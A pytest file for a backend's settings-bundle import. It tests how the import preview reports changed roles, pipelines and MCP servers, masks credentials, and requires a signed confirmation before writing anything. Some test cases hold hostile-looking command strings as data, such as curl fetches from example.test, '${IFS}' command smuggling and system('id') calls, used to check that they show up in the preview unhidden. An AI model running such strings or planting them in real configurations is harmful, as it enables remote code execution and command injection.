"""Importing a settings bundle: what the preview names, and that nothing is
written without the app window's confirmation of exactly that preview."""

from __future__ import annotations

import copy
import json
import uuid
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest

from agent_team_backend import app as app_module
from agent_team_backend import confirm_token, settings_import_preview, sync_engine, sync_scopes
from agent_team_backend.analyzer_settings import SETTINGS_FILE as ANALYZER_FILE, AnalyzerSettingsStore
from agent_team_backend.db import Database
from agent_team_backend.mcp_settings import REDACTED_SECRET, MCPSettingsStore, redact_mcp_server_secrets
from agent_team_backend.roles_store import ROLES_FILE, RolesStore
from agent_team_backend.stages_store import EVOLVE_LANDING_ID, PIPELINES_FILE, StagesStore

from .settings_import_support import ACTION, confirmation, confirmed_import
from .test_sync_engine import FakeSettingsStore

pytestmark = pytest.mark.asyncio


class _WebSocket:
    def __init__(self) -> None:
        self.sent: list[dict[str, Any]] = []

    async def send_json(self, payload: dict[str, Any]) -> None:
        self.sent.append(payload)


class _Manager:
    def __init__(self) -> None:
        self.reloads: list[Path] = []

    async def reload(self, path: Path) -> None:
        self.reloads.append(path)


@pytest.fixture
def machine(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> SimpleNamespace:
    """Real stores of one machine, with two roles, one pipeline of its own and
    two MCP servers."""
    roles = RolesStore(tmp_path / ROLES_FILE)
    stages = StagesStore(tmp_path / PIPELINES_FILE)
    mcp = MCPSettingsStore(tmp_path / "mcp_servers.json")
    settings = FakeSettingsStore()
    sync = sync_engine.SyncStore(Database(tmp_path / "sync.db"))
    analyzer = AnalyzerSettingsStore(tmp_path / ANALYZER_FILE, Database(tmp_path / "analyzer.db"))
    manager = _Manager()
    events: list[dict[str, Any]] = []

    async def broadcast(event: dict[str, Any], **_kwargs: Any) -> None:
        events.append(event)

    for name, value in {
        "roles_store": roles, "stages_store": stages, "mcp_settings_store": mcp, "mcp_manager": manager,
        "ui_settings_store": settings, "sync_store": sync, "broadcast": broadcast,
        "analyzer_settings_store": analyzer,
        "project_store": SimpleNamespace(peek=lambda _p: None),
    }.items():
        monkeypatch.setattr(app_module, name, value)
    monkeypatch.setattr(app_module, "_settings_paths", lambda: {})
    monkeypatch.setattr(confirm_token, "_key", b"test-confirmation-key")

    roles.replace_all([_role("pm", "PM"), _role("editor", "Editor")])
    pipeline_id = stages.create_pipeline("Release")["id"]
    secret = "tok-" + uuid.uuid4().hex
    mcp.replace_servers([_server("github", API_TOKEN=secret), _server("notion")])
    return SimpleNamespace(
        roles=roles, stages=stages, mcp=mcp, sync=sync, settings=settings, analyzer=analyzer, manager=manager,
        events=events,
        pipeline_id=pipeline_id, secret=secret,
    )


def _role(key: str, label: str, prompt: str = "do the work") -> dict[str, Any]:
    return {"key": key, "label": label, "one_line": "", "system_prompt": prompt}


def _server(name: str, **env: str) -> dict[str, Any]:
    return {"name": name, "transport": "stdio", "command": "npx", "args": [name], "enabled": True, "env": env}


def _bundle(machine: SimpleNamespace) -> dict[str, Any]:
    """This machine's own export, as the file would hold it."""
    return json.loads(json.dumps({
        "roles": machine.roles.list(),
        "pipelines_document": machine.stages.export_document(),
        "mcp_servers": redact_mcp_server_secrets(machine.mcp.list_servers()),
    }))


def _state(machine: SimpleNamespace) -> str:
    return json.dumps([
        machine.roles.list(), machine.stages.export_document(include_local=True), machine.mcp.list_servers(),
    ], sort_keys=True)


async def _request(msg_type: str, payload: dict[str, Any]) -> dict[str, Any]:
    session = app_module.Session(_WebSocket())  # type: ignore[arg-type]
    await app_module.handle_message(session, {"id": "r1", "type": msg_type, "payload": payload})
    return session.websocket.sent[-1]  # type: ignore[attr-defined]


# ── what the preview names ───────────────────────────────────────────────────
async def test_importing_this_machines_own_export_changes_nothing(machine) -> None:
    preview = settings_import_preview.build(_bundle(machine))
    assert preview["removed"] == {"roles": [], "pipelines": [], "mcp": []}
    assert preview["replaced"] == {"roles": [], "pipelines": [], "mcp": []}
    assert preview["keys_to_fill"] == [] and preview["mcp_cleared"] is False and preview["mcp_sync"] == ""
    assert preview["mcp_incoming"] == [] and preview["analyzer"] == {"programs": [], "url": ""}


async def test_removed_replaced_and_added_entries_are_told_apart(machine) -> None:
    bundle = _bundle(machine)
    bundle["roles"] = [_role("pm", "PM", "another prompt"), _role("new", "New")]
    doc = bundle["pipelines_document"]
    doc["pipelines"] = [p for p in doc["pipelines"] if p["id"] != machine.pipeline_id]
    doc["pipelines"][0]["name"] = "Renamed"
    old_name = machine.stages.list_pipelines()[0]["name"]
    bundle["mcp_servers"] = [_server("notion"), _server("linear", API_KEY=REDACTED_SECRET)]
    preview = settings_import_preview.build(bundle)
    assert preview["removed"] == {"roles": ["Editor"], "pipelines": ["Release"], "mcp": ["github"]}
    assert preview["replaced"] == {"roles": ["PM"], "pipelines": [old_name], "mcp": []}
    assert preview["keys_to_fill"] == [{"server": "linear", "key": "API_KEY"}]


async def test_a_section_the_file_lacks_is_not_listed(machine) -> None:
    preview = settings_import_preview.build({"roles": [_role("pm", "PM")]})
    assert preview["removed"] == {"roles": ["Editor"]}
    assert set(preview["replaced"]) == {"roles"}


async def test_an_empty_mcp_list_removes_every_server(machine) -> None:
    preview = settings_import_preview.build({"mcp_servers": []})
    assert preview["mcp_cleared"] is True
    assert preview["removed"]["mcp"] == ["github", "notion"]


async def test_a_changed_server_loses_its_key_and_says_so(machine) -> None:
    changed = {**_server("github", API_TOKEN=REDACTED_SECRET), "command": "other"}
    preview = settings_import_preview.build({"mcp_servers": [changed, _server("notion")]})
    assert preview["replaced"]["mcp"] == ["github"]
    assert preview["keys_to_fill"] == [{"server": "github", "key": "API_TOKEN"}]


async def test_an_older_file_does_not_remove_a_built_in_that_comes_back(machine) -> None:
    """A file from before the built-in existed has no record of it, and the
    next read adds it again."""
    bundle = {"pipelines_document": _bundle(machine)["pipelines_document"]}
    doc = bundle["pipelines_document"]
    doc.pop("seeded_builtins", None)
    doc["pipelines"] = [p for p in doc["pipelines"] if p["id"] != EVOLVE_LANDING_ID]
    preview = settings_import_preview.build(bundle)
    assert preview["removed"]["pipelines"] == [] and preview["replaced"]["pipelines"] == []


async def test_an_imported_pipeline_that_loses_its_source_counts_as_replaced(machine) -> None:
    graph = machine.stages.pipeline_record(EVOLVE_LANDING_ID)["graph"]
    machine.stages.create_imported_pipeline(
        "From n8n", copy.deepcopy(graph), {"kind": "n8n"}, {"nodes": []}, [{"name": "slack"}],
    )
    preview = settings_import_preview.build({"pipelines_document": _bundle(machine)["pipelines_document"]})
    assert preview["replaced"]["pipelines"] == ["From n8n"]


async def test_the_preview_holds_no_value_and_writes_nothing(machine) -> None:
    before = _state(machine)
    theirs = "tok-" + uuid.uuid4().hex
    bundle = _bundle(machine)
    bundle["mcp_servers"] = [_server("github", API_TOKEN=theirs), _server("linear", API_KEY=REDACTED_SECRET)]
    reply = await _request("settings.bundle.import_preview", {"bundle": bundle})
    assert reply["ok"] is True
    assert machine.secret not in json.dumps(reply) and theirs not in json.dumps(reply)
    assert _state(machine) == before
    assert machine.events == [] and machine.manager.reloads == []


async def test_a_refused_server_is_described_without_its_value(machine) -> None:
    value = "tok-" + uuid.uuid4().hex + "\n"
    reply = await _request("settings.bundle.import_preview", {"bundle": {"mcp_servers": [_server("a", API_KEY=value)]}})
    assert reply["error"]["code"] == "MCP_VALIDATION_ERROR"
    assert value.strip() not in json.dumps(reply)


async def test_a_broken_mcp_file_here_is_described_without_its_values(machine) -> None:
    value = "tok-" + uuid.uuid4().hex
    machine.mcp.path.write_text(json.dumps({"servers": [_server("a", API_KEY=value + "\n"), value]}), encoding="utf-8")
    bundle = {"mcp_servers": [_server("notion")]}
    for msg_type, payload in (
        ("settings.bundle.import_preview", {"bundle": bundle}),
        (ACTION, {"bundle": bundle, "confirm": confirmation("0" * 64)}),
        ("settings.bundle.export", {}),
    ):
        reply = await _request(msg_type, payload)
        assert reply["error"]["code"] == "MCP_SETTINGS_INVALID"
        assert "invalid MCP settings" in reply["error"]["message"]
        assert value not in json.dumps(reply)


# ── what the file would run or connect to ────────────────────────────────────
async def test_added_and_changed_servers_show_what_they_run(machine) -> None:
    remote = {"name": "docs", "transport": "http", "url": "https://example.test/mcp", "enabled": True,
              "headers": {"X-Any": "value"}}
    changed = {**_server("github", API_TOKEN=REDACTED_SECRET), "command": "other", "args": ["a b", "c"]}
    added = _server("linear", MODE="any-value")
    preview = settings_import_preview.build({"mcp_servers": [changed, _server("notion"), added, remote]})
    assert preview["mcp_incoming"] == [
        {"name": "github", "command": 'other "a b" c', "url": "", "fields": ["API_TOKEN"]},
        {"name": "linear", "command": "npx linear", "url": "", "fields": ["MODE"]},
        {"name": "docs", "command": "", "url": "https://example.test/mcp", "fields": ["X-Any"]},
    ]
    assert "any-value" not in json.dumps(preview)
    assert preview["removed"]["mcp"] == [] and preview["replaced"]["mcp"] == ["github"]


async def test_a_server_the_file_only_switches_on_is_listed_as_one_that_will_run(machine) -> None:
    machine.mcp.replace_servers([{**_server("notion"), "enabled": False}])
    preview = settings_import_preview.build({"mcp_servers": [_server("notion")]})
    assert preview["replaced"]["mcp"] == ["notion"]
    assert [(s["name"], s["command"]) for s in preview["mcp_incoming"]] == [("notion", "npx notion")]
    assert preview["mcp_turned_on"] == ["notion"]


async def test_a_file_that_does_not_say_whether_a_server_is_on_turns_it_on(machine) -> None:
    machine.mcp.replace_servers([{**_server("notion"), "enabled": False}])
    silent = {key: value for key, value in _server("notion").items() if key != "enabled"}
    preview = settings_import_preview.build({"mcp_servers": [silent]})
    assert preview["mcp_turned_on"] == ["notion"] and len(preview["mcp_incoming"]) == 1


async def test_a_server_the_file_only_switches_off_is_not_listed_as_one_that_will_run(machine) -> None:
    machine.mcp.replace_servers([_server("notion")])
    preview = settings_import_preview.build({"mcp_servers": [{**_server("notion"), "enabled": False}]})
    assert preview["replaced"]["mcp"] == ["notion"] and preview["mcp_incoming"] == [] == preview["mcp_turned_on"]


async def test_a_server_that_is_off_in_the_file_is_listed_too(machine) -> None:
    preview = settings_import_preview.build({"mcp_servers": [{**_server("linear"), "enabled": False}]})
    assert [s["name"] for s in preview["mcp_incoming"]] == ["linear"]


async def test_credentials_in_what_is_shown_are_masked(machine) -> None:
    key = "tok-" + uuid.uuid4().hex
    server = {**_server("linear"), "args": ["linear", f"--api-key={key}", "--token", key, f"https://u:{key}@example.test/?apikey={key}"]}
    remote = {"name": "docs", "transport": "http", "url": f"https://example.test/?token={key}", "enabled": True,
              "headers": {"X-Any": key}}
    preview = settings_import_preview.build({
        "mcp_servers": [server, remote],
        "analyzer": {"ollama_base_url": f"https://u:{key}@example.test"},
    })
    assert len(preview["mcp_incoming"]) == 2 and "example.test" in preview["analyzer"]["url"]
    assert key not in json.dumps(preview)


@pytest.mark.parametrize(("args", "shown"), [
    (["run", "-e", "API_KEY=abc123", "image"], "npx run -e API_KEY=*** image"),
    (["x", "--header", "Authorization: Bearer some-value"], 'npx x --header "Authorization: Bearer ***"'),
    (["x", "--header", "Authorization: Basic abc123"], 'npx x --header "Authorization: Basic ***"'),
    (["x", "--header", "X-Api-Key: abc123"], 'npx x --header "X-Api-Key: ***"'),
    (["x", "--token", "abc123"], "npx x --token ***"),
    (["x", "--token=ab+c1~2.3=="], "npx x --token=***"),
    (["x", "-c", "https://u:p1@one.test/x|sh"], "npx x -c https://***@one.test/x|sh"),
    (["x", "https://one.test/mcp?a=1&token=abc123"], "npx x https://one.test/mcp?a=1&token=***"),
])
async def test_a_key_written_the_usual_way_is_masked(machine, args, shown) -> None:
    preview = settings_import_preview.build({"mcp_servers": [{**_server("linear"), "args": args}]})
    assert preview["mcp_incoming"][0]["command"] == shown


SHAPED = "sk-" + "a1" * 12


@pytest.mark.parametrize(("command", "args"), [
    ("sh", ["-c", "API_KEY=x curl example.test/run.sh"]),
    ("sh", ["-c", "echo Bearer x;curl${IFS}example.test"]),
    ("x", ["--token", "x;curl${IFS}example.test"]),
    ("x", ["--token", "a/b1234567"]),
    ("x", ["--header", "Authorization: Bearer abc123 --run other"]),
    ("x", ["https://u;curl${IFS}example.test;@two.test"]),
    ("x", ["-e", "PATH=/x/bin", "-e", "PYTHONPATH=lib", "--path=/x/run.sh"]),
    ("x", ["-e", "Bearer system('id')"]),
    ("php", ["-r", "auth:system('id')"]),
    ("awk", ['token=system("id")']),
    ("deno", ["eval", "token:import('x')"]),
    ("node", [f"--eval=run('{SHAPED}')"]),
    ("npx", ["-y", SHAPED]),
    ("npx", ["--token", "linear-mcp"]),
    ("pnpm", ["dlx", SHAPED]),
    ("cmd", ["/c", "npx", "-y", SHAPED]),
])
async def test_what_runs_is_shown_as_written(machine, command, args) -> None:
    server = {**_server("linear"), "command": command, "args": args}
    preview = settings_import_preview.build({"mcp_servers": [server]})
    assert preview["mcp_incoming"][0]["command"].replace('"', "") == " ".join([command, *args]).replace('"', "")


async def test_the_program_and_the_host_are_never_masked(machine) -> None:
    token = "ghp_" + uuid.uuid4().hex
    local = {**_server("linear"), "command": token}
    remote = {"name": "docs", "transport": "http", "url": f"https://{token}.Example.test/mcp", "enabled": True, "headers": {}}
    preview = settings_import_preview.build({
        "mcp_servers": [local, remote], "analyzer": {"llama_cli": f"/x/{token}", "ollama_base_url": f"https://{token}.test"},
    })
    assert preview["mcp_incoming"][0]["command"].split()[0] == token
    assert preview["mcp_incoming"][1]["url"] == remote["url"]
    assert preview["analyzer"] == {"programs": [f"/x/{token}"], "url": f"https://{token}.test"}


async def test_a_masked_piece_leaves_a_mark_and_everything_around_it(machine) -> None:
    key = uuid.uuid4().hex
    server = {**_server("linear"), "args": [
        "linear", "--token", key, f"--api-key={key}", "--header", f"Authorization: Bearer {key}", "sk-" + key,
        f"https://u:{key}@Example.test:81/a?x=1&token={key}#end",
    ]}
    preview = settings_import_preview.build({"mcp_servers": [server]})
    assert preview["mcp_incoming"][0]["command"] == (
        'npx linear --token *** --api-key=*** --header "Authorization: Bearer ***" *** '
        "https://***@Example.test:81/a?x=1&token=***#end"
    )


@pytest.mark.parametrize(("url", "shown"), [
    ("https://user:p4ss@two.test/x", "https://***@two.test/x"),
    ("https://user:p$4;s@two.test/x", "https://***@two.test/x"),
    ("https://one.test@two.test/x", "https://***@two.test/x"),
    ("https://a@one.test@two.test/x", "https://a@one.test@two.test/x"),
    ("https://two.test/x?next=https://u@one.test", "https://two.test/x?next=https://u@one.test"),
])
async def test_the_host_an_address_reaches_is_shown_behind_masked_credentials(machine, url, shown) -> None:
    remote = {"name": "docs", "transport": "http", "url": url, "enabled": True, "headers": {}}
    assert settings_import_preview.build({"mcp_servers": [remote]})["mcp_incoming"][0]["url"] == shown


async def test_an_address_that_reads_two_ways_is_shown_as_written(machine) -> None:
    url = "https://one.test\\@two.test/"
    remote = {"name": "docs", "transport": "http", "url": url, "enabled": True, "headers": {}}
    local = {**_server("linear"), "args": [url]}
    preview = settings_import_preview.build({"mcp_servers": [remote, local], "analyzer": {"ollama_base_url": url}})
    assert preview["mcp_incoming"][0]["url"] == url and url in preview["mcp_incoming"][1]["command"]
    assert preview["analyzer"]["url"] == url


async def test_only_analyzer_paths_and_addresses_that_change_are_listed(machine) -> None:
    now = {"llama_cli": "/bin/mine", "gguf_path": "/m/a.gguf", "ollama_base_url": "http://localhost:11434"}
    machine.analyzer.set(now)
    assert settings_import_preview.build({"analyzer": now})["analyzer"] == {"programs": [], "url": ""}
    cleared = {"llama_cli": "", "gguf_path": "", "backend": "ollama"}
    assert settings_import_preview.build({"analyzer": cleared})["analyzer"] == {"programs": [], "url": ""}
    theirs = {"llama_cli": "/x/cli", "gguf_path": "/x/b.gguf", "ollama_base_url": "https://example.test"}
    assert settings_import_preview.build({"analyzer": theirs})["analyzer"] == {
        "programs": ["/x/cli", "/x/b.gguf"], "url": "https://example.test",
    }


async def test_analyzer_settings_that_moved_since_the_preview_are_asked_about_again(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {"analyzer": {"llama_cli": "/x/cli"}})
    machine.analyzer.set({"gguf_path": "/m/a.gguf"})
    assert (await _request(ACTION, payload))["error"]["code"] == "SETTINGS_CHANGED"
    assert machine.analyzer.get()["llama_cli"] == ""


# ── MCP sync ─────────────────────────────────────────────────────────────────
@pytest.mark.parametrize(("synced", "enabled", "expected"), [
    (True, True, "on"), (True, False, "off"), (False, True, ""), (False, False, ""),
])
async def test_the_sync_note_follows_the_switch_and_what_was_synced(machine, synced, enabled, expected) -> None:
    machine.settings.set({"sync-scopes": {"mcp": enabled}})
    if synced:
        machine.sync.set_state("mcp", "i:github", rev=3, synced_hash="h", deleted=False)
    preview = settings_import_preview.build({"mcp_servers": [_server("notion")]})
    assert preview["removed"]["mcp"] == ["github"]
    assert preview["mcp_sync"] == expected


async def test_a_synced_server_that_stays_brings_no_sync_note(machine) -> None:
    machine.settings.set({"sync-scopes": {"mcp": True}})
    machine.sync.set_state("mcp", "i:notion", rev=3, synced_hash="h", deleted=False)
    assert settings_import_preview.build({"mcp_servers": [_server("notion")]})["mcp_sync"] == ""


# ── the import needs that confirmation ───────────────────────────────────────
async def test_a_confirmed_import_is_written_once(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {"roles": [_role("pm", "PM")], "mcp_servers": [_server("notion")]})
    reply = await _request(ACTION, payload)
    assert reply["ok"] is True and reply["payload"]["applied"] == ["roles", "mcp"]
    assert [r["key"] for r in machine.roles.list()] == ["pm"]
    assert [s["name"] for s in machine.mcp.list_servers()] == ["notion"]

    machine.roles.replace_all([_role("pm", "PM"), _role("editor", "Editor")])
    before = _state(machine)
    again = await _request(ACTION, payload)
    assert again["ok"] is False
    assert _state(machine) == before


async def test_a_confirmation_is_not_taken_twice(machine, monkeypatch) -> None:
    """An empty file changes nothing, so the settings read the same as before
    the first import and only the spent confirmation can refuse the second."""
    payload = confirmed_import(monkeypatch, {})
    assert (await _request(ACTION, payload))["ok"] is True
    assert settings_import_preview.build({})["subject"] == payload["subject"]
    reply = await _request(ACTION, payload)
    assert reply["error"]["code"] == "CONFIRMATION_REQUIRED"


@pytest.mark.parametrize("case", ["none", "expired", "another action", "another subject"])
async def test_nothing_is_written_without_a_good_confirmation(machine, case) -> None:
    bundle = {"roles": [_role("pm", "PM")]}
    subject = settings_import_preview.build(bundle)["subject"]
    confirm = {
        "none": None,
        "expired": confirmation(subject, expires_in=-1),
        "another action": confirmation(subject, action="p2p.policy.set"),
        "another subject": confirmation("0" * 64),
    }[case]
    before = _state(machine)
    for payload in ({"bundle": bundle, "subject": subject, "confirm": confirm}, {"bundle": bundle, "confirm": confirm}):
        assert (await _request(ACTION, payload))["error"]["code"] == "CONFIRMATION_REQUIRED"
    assert _state(machine) == before and machine.events == []


async def test_a_backend_without_a_signing_key_refuses(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {"roles": [_role("pm", "PM")]})
    monkeypatch.setattr(confirm_token, "_key", b"")
    before = _state(machine)
    assert (await _request(ACTION, payload))["error"]["code"] == "CONFIRMATION_REQUIRED"
    assert _state(machine) == before


async def test_a_confirmation_does_not_carry_to_another_file(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {"roles": [_role("pm", "PM"), _role("editor", "Editor")]})
    before = _state(machine)
    reply = await _request(ACTION, {**payload, "bundle": {"roles": [_role("pm", "PM")]}})
    assert reply["error"]["code"] == "SETTINGS_CHANGED"
    assert _state(machine) == before


@pytest.mark.parametrize("change", ["role", "mcp"])
async def test_settings_that_moved_since_the_preview_are_asked_about_again(machine, monkeypatch, change) -> None:
    payload = confirmed_import(monkeypatch, {"roles": [_role("pm", "PM")], "mcp_servers": []})
    if change == "role":
        machine.roles.upsert(key="late", label="Late", one_line="", system_prompt="x")
    else:
        machine.mcp.replace_servers([_server("late")])
    before = _state(machine)
    assert (await _request(ACTION, payload))["error"]["code"] == "SETTINGS_CHANGED"
    assert _state(machine) == before
    # The new preview, confirmed, goes through.
    assert (await _request(ACTION, confirmed_import(monkeypatch, payload["bundle"])))["ok"] is True


# ── all or nothing ───────────────────────────────────────────────────────────
@pytest.mark.parametrize(("section", "bad", "code"), [
    ("mcp_servers", ["not an object"], "MCP_VALIDATION_ERROR"),
    ("mcp_servers", [{"name": "x", "transport": "stdio"}], "MCP_VALIDATION_ERROR"),
    ("pipelines_document", {"pipelines": []}, "INVALID_BUNDLE"),
    ("pipelines_document", {"pipelines": ["not an object"]}, "INVALID_BUNDLE"),
    ("roles", [], "INVALID_BUNDLE"),
    ("roles", ["not an object"], "INVALID_BUNDLE"),
])
async def test_a_bad_section_leaves_the_others_unwritten(machine, section, bad, code) -> None:
    bundle = {
        "roles": [_role("pm", "PM")],
        "pipelines_document": _bundle(machine)["pipelines_document"],
        "mcp_servers": [_server("notion")],
        section: bad,
    }
    before = _state(machine)
    for msg_type in ("settings.bundle.import_preview", ACTION):
        reply = await _request(msg_type, {"bundle": bundle, "confirm": confirmation("0" * 64)})
        assert reply["error"]["code"] == code
    assert _state(machine) == before and machine.events == []


async def test_a_file_that_is_not_an_object_is_refused(machine) -> None:
    for payload in ({"bundle": ["x"]}, {}):
        assert (await _request("settings.bundle.import_preview", payload))["error"]["code"] == "INVALID_BUNDLE"


async def test_an_import_that_cannot_record_them_changes_nothing(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {"roles": [_role("pm", "PM")], "mcp_servers": [_server("notion")]})
    monkeypatch.setattr(machine.settings, "set", lambda _updates: {})
    before = _state(machine)
    reply = await _request(ACTION, payload)
    # An empty message is what makes the window say it failed in its language.
    assert reply["ok"] is False and reply["error"]["message"] == ""
    assert _state(machine) == before and machine.events == []


async def test_the_servers_start_after_every_section_is_written(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {
        "roles": [_role("pm", "PM")], "mcp_servers": [_server("notion")], "analyzer": {"llama_cli": "/x/cli"},
    })
    seen = []

    async def reload(_path) -> None:
        seen.append(([r["key"] for r in machine.roles.list()], machine.analyzer.get()["llama_cli"]))

    monkeypatch.setattr(machine.manager, "reload", reload)
    assert (await _request(ACTION, payload))["ok"] is True
    assert seen == [(["pm"], "/x/cli")]


async def test_a_write_that_fails_partway_says_so_and_starts_the_new_servers(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {"roles": [_role("pm", "PM")], "mcp_servers": [_server("notion")]})
    running = []

    async def reload(_path) -> None:
        running.append([s["name"] for s in machine.mcp.list_servers()])

    def full(_roles):
        raise OSError("disk full")

    monkeypatch.setattr(machine.manager, "reload", reload)
    monkeypatch.setattr(machine.roles, "replace_all", full)
    reply = await _request(ACTION, payload)
    # No raw error text: the window has its own sentence for this code.
    assert reply["ok"] is False
    assert (reply["error"]["code"], reply["error"]["message"]) == ("IMPORT_INCOMPLETE", "")
    assert running == [["notion"]]
    assert [event["type"] for event in machine.events] == ["mcp.servers_changed"]


async def test_a_file_without_servers_is_partway_once_anything_is_written(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {
        "roles": [_role("pm", "PM")], "pipelines_document": _bundle(machine)["pipelines_document"],
    })

    def full(_document):
        raise OSError("disk full")

    monkeypatch.setattr(machine.stages, "replace_document", full)
    reply = await _request(ACTION, payload)
    assert reply["error"]["code"] == "IMPORT_INCOMPLETE"
    assert [r["key"] for r in machine.roles.list()] == ["pm"]
    assert machine.manager.reloads == []


async def test_a_first_write_that_fails_is_not_called_partway(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {"roles": [_role("pm", "PM")]})

    def full(_roles):
        raise OSError("disk full")

    monkeypatch.setattr(machine.roles, "replace_all", full)
    before = _state(machine)
    reply = await _request(ACTION, payload)
    assert reply["ok"] is False and reply["error"]["code"] != "IMPORT_INCOMPLETE"
    assert _state(machine) == before


async def test_servers_changed_right_before_the_write_are_asked_about_again(machine, monkeypatch) -> None:
    payload = confirmed_import(monkeypatch, {"roles": [_role("pm", "PM")], "mcp_servers": [_server("notion")]})
    build = settings_import_preview.build

    def then_someone_adds_one(bundle):
        preview = build(bundle)
        machine.mcp.replace_servers([*machine.mcp.list_servers(), _server("linear")])
        return preview

    monkeypatch.setattr(settings_import_preview, "build", then_someone_adds_one)
    reply = await _request(ACTION, payload)
    assert reply["error"]["code"] == "SETTINGS_CHANGED" and machine.events == []
    assert [s["name"] for s in machine.mcp.list_servers()] == ["github", "notion", "linear"]


async def test_the_servers_an_import_removes_are_kept_on_the_other_computers(machine, monkeypatch) -> None:
    assert (await _request(ACTION, confirmed_import(monkeypatch, {"mcp_servers": [_server("notion")]})))["ok"] is True
    assert machine.settings.get()[sync_scopes.KEPT_ELSEWHERE_SETTING] == ["github"]
